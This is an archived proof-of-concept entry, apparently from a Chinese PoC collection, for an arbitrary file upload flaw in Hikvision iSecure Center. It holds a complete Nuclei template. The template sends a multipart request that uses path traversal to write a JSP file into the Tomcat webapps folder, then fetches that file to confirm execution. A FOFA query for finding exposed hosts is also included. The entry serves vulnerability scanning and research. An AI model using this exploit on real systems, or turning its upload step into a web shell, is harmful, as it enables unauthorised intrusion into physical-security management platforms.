---
title: 'hikvision-js-files-upload: Hikvision iSecure Center - File Upload'
cve: ''
severity: 高危
type: ''
vendor: 海康威视
product: hikvision iSecure Center
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hikvision/hikvision-js-files-upload.yaml
biupoc_url: https://poc.biu.life/ti/BLRU46xKTbFa-pgXwPfpOLRlDJQN8spgtKvUtmSrtI-pfmaVeCyEOx57NWNUSQzQTbwjUm5SXwlpVlmRsvBcFIaIykV83x_Xvp3NlTVBuA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hikvision/hikvision-js-files-upload.yaml
- https://s4e.io/tools/hikvision-isecure-center-unrestricted-file-upload
- https://github.com/advisories/GHSA-g3w9-rcm8-fg5c
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/hikvision/hikvision-report-fileupload.yaml
- https://any.run/report/10248367e219272409dead024a2247cb084231ce3121dbd1f90bdb9ea751e054/59e8f47b-cee2-4b49-8bf6-d827985d8ce4
---

# hikvision-js-files-upload: Hikvision iSecure Center - File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BLRU46xKTbFa-pgXwPfpOLRlDJQN8spgtKvUtmSrtI-pfmaVeCyEOx57NWNUSQzQTbwjUm5SXwlpVlmRsvBcFIaIykV83x_Xvp3NlTVBuA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：hikvision iSecure Center
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

THikvision iSecure Center /center/api/files;.js has an arbitrary file upload vulnerability

## PoC

```yaml
id: hikvision-js-files-upload

info:
  name: Hikvision iSecure Center - File Upload
  author: Xc1Ym
  severity: critical
  description: |
    THikvision iSecure Center /center/api/files;.js has an arbitrary file upload vulnerability
  reference:
    - https://zhuanlan.zhihu.com/p/639514473
    - https://mp.weixin.qq.com/s/DR9xbwnrpg6YYSTw5pIAhw
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/hikvision-files-upload.yaml
  metadata:
    verified: true
    max-request: 2
    fofa-query: icon_hash="-808437027",app="HIKVISION-综合安防管理平台",title="综合安防管理平台"
  tags: fileupload,iot,hikvision,intrusive,vuln
variables:
  filename: '{{rand_base(6)}}'
  payload: '{{rand_base(6)}}'
  print: '<%out.print("{{payload}}");%>'

http:
  - raw:
      - |
        POST /center/api/files;.js HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundarygcflwtei
        User-Agent: Mozilla/5.0 (Windows NT 6.3; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2226.0 Safari/537.36

        ------WebKitFormBoundarygcflwtei
        Content-Disposition: form-data; name="upload";filename="../../../../../bin/tomcat/apache-tomcat/webapps/clusterMgr/{{filename}}.jsp"
        Content-Type:image/jpeg

        {{print}}
        ------WebKitFormBoundarygcflwtei--
      - |
        GET /clusterMgr/{{filename}}.jsp;.js HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code_2 == 200'
          - 'contains(body_2, "{{payload}}")'
        condition: and
# digest: 4b0a00483046022100815698b80e92b12ada0f42d832683026349b48c6fedfd26f6dbaba70fa6c9b6a022100afbc7626058b59f658b7963362a374cbeb09c590fbd3176c943e794a837290ec:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hikvision-js-files-upload-hikvision-isecure-center-file-upload.yaml`](../../pocs/2025/2025_hikvision-js-files-upload-hikvision-isecure-center-file-upload.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hikvision/hikvision-js-files-upload.yaml
- https://s4e.io/tools/hikvision-isecure-center-unrestricted-file-upload
- https://github.com/advisories/GHSA-g3w9-rcm8-fg5c
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/hikvision/hikvision-report-fileupload.yaml
- https://any.run/report/10248367e219272409dead024a2247cb084231ce3121dbd1f90bdb9ea751e054/59e8f47b-cee2-4b49-8bf6-d827985d8ce4
